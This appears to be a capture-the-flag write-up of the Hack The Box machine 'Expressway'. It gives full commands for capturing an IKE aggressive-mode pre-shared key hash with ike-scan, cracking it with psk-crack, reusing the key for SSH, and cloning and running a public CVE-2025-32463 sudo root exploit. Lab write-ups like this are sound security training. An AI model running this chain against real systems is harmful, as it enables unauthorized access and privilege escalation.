---
title: "HTB: Expressway"
subtitle: "Linux · Season 9"
date: 2026-12-09T09:00:00+01:00
description: "IKE aggressive mode on UDP 500 leaked a PSK hash. psk-crack found the password, SSH gave a shell, and CVE-2025-32463 gave root."
tags: ["htb", "linux", "ike", "ipsec", "privesc"]
aliases: ["/posts/htb-expressway/"]
draft: false
---
|  |  |
| --- | --- |
| **Platform** | Hack The Box (Season 9) |
| **Difficulty** | Easy |
| **Operating system** | Linux |
| **Skills** | IKE/IPSec enumeration, PSK cracking, SSH, sudo privilege escalation |

## Overview

Expressway had SSH on TCP and an IPSec VPN service on UDP 500. The VPN was using aggressive mode with a pre-shared key, and that key cracked.

## Enumeration

The TCP scan was not interesting beyond SSH. The UDP scan showed:

```text
500/udp open isakmp
```

ISAKMP is used by IKE for IPSec VPNs. I checked the service with the IKE discovery scripts:

```bash
sudo nmap -sU -p500 --script ike-version <target>
ike-scan -M <target>
```

Aggressive mode responded. I ran an aggressive scan with the ID that the server returned:

```bash
sudo ike-scan -A <target>
```

The output showed:

```text
ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
Auth=PSK
```

The identity `ike@expressway.htb` was useful later for both the scan and the login. The handshake also supported XAUTH.

## Cracking the PSK

Using aggressive mode with the ID, I captured the hash material:

```bash
sudo ike-scan -M -A -P -R --id=ike@expressway.htb <target>
```

`ike-scan` printed the parameter blob for cracking. I saved the PSK output and ran `psk-crack` with rockyou:

```bash
psk-crack -d /usr/share/wordlists/rockyou.txt -v ike.psk
```

It matched a dictionary word. The pre-shared key doubled as the SSH password for `ike@expressway.htb`.

I added the hostname to `/etc/hosts` and logged in:

```bash
ssh ike@expressway.htb
```

## Privilege escalation

I read the user flag. `sudo -l` was not informative enough here, so I checked the sudo version and the kernel, then reached for a recent sudo vulnerability.

The box was vulnerable to CVE-2025-32463 (sudo chroot privilege escalation). I cloned the public exploit on my machine, copied it to the target, and ran it:

```bash
git clone https://github.com/kh4sh3i/CVE-2025-32463.git
cd CVE-2025-32463
chmod +x exploit.sh
./exploit.sh
```

On the target the exploit gave a root shell. I read the root flag.

## Why this works

- IKE aggressive mode can return enough material to attack a pre-shared key offline.
- The PSK was weak and also reused as the SSH password.
- The sudo package version had a local privilege escalation.

## What I take from it

- Run a UDP scan on HTB machines. A TCP-only scan would have missed the whole path.
- Try `ike-scan` on UDP 500. Aggressive mode with PSK is a common weakness in VPN labs.
- If you find a VPN PSK, test it against SSH and other services. Password reuse is common.

## What I'd do differently next time

I would save the `ike-scan` output with `tee` from the first run and keep the PSK file in a dedicated folder. Re-running the handshake is fast, but keeping the output makes the writeup cleaner.

Machine: [HTB — Expressway](https://app.hackthebox.com/machines/Expressway)
